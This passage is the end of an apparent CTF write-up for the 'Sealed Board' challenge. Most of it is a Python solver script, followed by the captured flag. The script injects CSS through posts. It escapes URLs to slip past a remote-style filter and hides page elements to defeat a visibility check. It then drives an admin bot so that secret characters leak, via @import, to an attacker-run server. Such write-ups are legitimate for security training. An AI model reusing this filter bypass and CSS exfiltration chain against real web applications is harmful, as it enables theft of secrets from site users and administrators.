    Minimally CSS-escape a URL to bypass hasRemoteStyleReference():
      \\68ttp:  → breaks \\b(?:https?)\\s*: regex (no word boundary before \\68)
      \\2f/    → avoids literal "//" substring
    CSS parser still resolves escapes → valid URL.
    """
    return (url
            .replace("http://",  "\\68ttp:\\2f/")
            .replace("https://", "\\68ttps:\\2f/"))


def make_payload(attacker: str, prefix: str, alphabet: str, tag: str) -> str:
    """
    Build the HTML payload to inject as a post (must be ≤320 chars).
    Two <style> blocks:
      1. @import with CSS-escaped URL → loads full CSS from attacker server
      2. Inline prelude:
         - #page{content-visibility:hidden}  ← makes #flag's checkVisibility()=false
                                               (guardian bypass; spec default opts)
         - #flag{display:block!important}     ← overrides IIFE's inline display:none
                                               so guardian falls through to restore
    """
    ep = urllib.parse.quote(prefix, safe="")
    ea = urllib.parse.quote(alphabet, safe="")
    et = urllib.parse.quote(tag, safe="")
    css_url = f"{attacker}/c?p={ep}&a={ea}&t={et}"
    escaped = css_escape_url(css_url)
    prelude = "#page{content-visibility:hidden}#flag{display:block!important}"
    return f'<style>@import "{escaped}";</style><style>{prelude}</style>x'


def register_and_post(target: str, payload: str) -> int | None:
    """Register a throwaway account and create a single post."""
    s = requests.Session()
    user = "u" + secrets.token_hex(4)
    pwd = secrets.token_hex(8)

    r = s.post(f"{target}/register",
               data={"username": user, "password": pwd},
               allow_redirects=False)
    if r.status_code not in (200, 302):
        print(f"[-] Register failed: {r.status_code}")
        return None

    r = s.post(f"{target}/post",
               data={"post": payload},
               allow_redirects=False)
    try:
        data = r.json()
    except Exception:
        print(f"[-] Post failed: {r.text[:200]}")
        return None

    if not data.get("ok"):
        print(f"[-] Post failed: {data}")
        return None

    pid = data["post"]["id"]
    print(f"[+] User '{user}' → post #{pid}")
    return pid


def trigger_bot(bot: str, path: str, team_id: str = "solver") -> str | None:
    """Ask admin bot to visit a webapp path."""
    url = f"{bot}/visit?url={urllib.parse.quote(path, safe='/?:=&')}"
    try:
        r = requests.get(url, headers={"X-Team-Id": team_id}, timeout=10)
        data = r.json()
    except Exception as e:
        print(f"[-] Bot request failed: {e}")
        return None
    job_id = data.get("job_id")
    if not job_id:
        print(f"[-] Bot error: {data}")
    return job_id


def wait_bot_done(bot: str, job_id: str, timeout: float = 60.0):
    """Poll bot job status until finished."""
    deadline = time.time() + timeout
    while time.time() < deadline:
        try:
            r = requests.get(f"{bot}/visit/{job_id}", timeout=5)
            status = r.json().get("status", "")
            if status in ("ok", "error"):
                return status
        except Exception:
            pass
        time.sleep(2)
    return "timeout"


def drain_hits(tag: str, timeout: float = 5.0) -> str | None:
    """Drain the hit queue and return the guess matching our tag."""
    deadline = time.time() + timeout
    result = None
    while time.time() < deadline:
        try:
            item = hit_queue.get(timeout=0.5)
            if item["tag"] == tag:
                result = item["guess"]
        except queue.Empty:
            if result is not None:
                break
    return result


# ─── Orchestrator ─────────────────────────────────────────────────────────────

def solve(args):
    prefix = args.prefix
    alphabet = args.alphabet

    print(json.dumps({
        "stage": "start", "prefix": prefix, "alphabet": alphabet,
        "attacker": args.attacker, "target": args.target, "bot": args.bot,
    }, indent=2), flush=True)

    while not prefix.endswith("}"):
        tag = secrets.token_hex(4)
        payload = make_payload(args.attacker, prefix, alphabet, tag)

        if len(payload) > 320:
            print(json.dumps({
                "stage": "error", "message": "payload too long",
                "length": len(payload), "max": 320,
            }), flush=True)
            return

        print(json.dumps({
            "stage": "position", "position": len(prefix),
            "prefix": prefix, "payload_len": len(payload), "tag": tag,
        }), flush=True)

        # Step 1: Register + Post (once per prefix)
        pid = register_and_post(args.target, payload)
        if pid is None:
            time.sleep(2)
            continue

        # Step 2: Trigger bot once
        while True:
            job_id = trigger_bot(args.bot, f"/post/{pid}", args.team_id)
            if job_id:
                break
            print(json.dumps({
                "stage": "bot_wait", "message": "retrying in 10s",
            }), flush=True)
            time.sleep(10)

        print(json.dumps({
            "stage": "bot_triggered", "job_id": job_id, "post_id": pid,
        }), flush=True)

        # Step 3: Wait for bot completion + hit callback
        guess = None
        bot_status = None
        while guess is None:
            # Poll bot status if not done yet
            if bot_status is None:
                try:
                    r = requests.get(f"{args.bot}/visit/{job_id}", timeout=5)
                    st = r.json().get("status", "")
                    if st in ("ok", "error"):
                        bot_status = st
                        print(json.dumps({
                            "stage": "bot_done", "status": st,
                            "job_id": job_id, "post_id": pid,
                        }), flush=True)
                except Exception:
                    pass

            # Check for hit callback
            try:
                item = hit_queue.get(timeout=2)
                if item["tag"] == tag:
                    guess = item["guess"]
            except queue.Empty:
                pass

        prefix += guess
        print(json.dumps({
            "stage": "found", "guess": guess, "prefix": prefix,
            "post_id": pid, "job_id": job_id,
        }), flush=True)
        time.sleep(args.step_delay)

    print(json.dumps({"ok": True, "flag": prefix}, indent=2))


def main():
    ap = argparse.ArgumentParser(
        description="Sealed Board CTF — CSS ligature exfiltration exploit")
    ap.add_argument("--attacker", required=True,
                    help="Attacker server URL reachable from admin bot "
                         "(e.g., http://YOUR_IP:8000)")
    ap.add_argument("--target", default="http://localhost:5000",
                    help="Webapp URL")
    ap.add_argument("--bot", default="http://localhost:5001",
                    help="Admin bot URL")
    ap.add_argument("--prefix", default="codegate2026{",
                    help="Known flag prefix")
    ap.add_argument("--alphabet",
                    default="abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789_}",
                    help="Candidate characters")
    ap.add_argument("--port", type=int, default=8000,
                    help="Attacker server listen port")
    ap.add_argument("--team-id", default="solver",
                    help="Team ID header for bot rate limiting")
    ap.add_argument("--step-delay", type=float, default=1.0,
                    help="Delay between successful steps (seconds)")
    ap.add_argument("--retry-delay", type=float, default=3.0,
                    help="Delay before retrying a failed step (seconds)")
    args = ap.parse_args()

    # Start Flask server in background thread
    server = threading.Thread(
        target=lambda: app.run(host="0.0.0.0", port=args.port, threaded=True),
        daemon=True,
    )
    server.start()
    print(f"[*] Attacker server listening on 0.0.0.0:{args.port}")
    time.sleep(0.5)

    try:
        solve(args)
    except KeyboardInterrupt:
        print("\n[*] Interrupted")


if __name__ == "__main__":
    main()
```
{% endraw %}
   
### 7. Flag

```
codegate2026{bfb4UsBy7OajV4p55QFOjDEEbZaaK1zI}
```
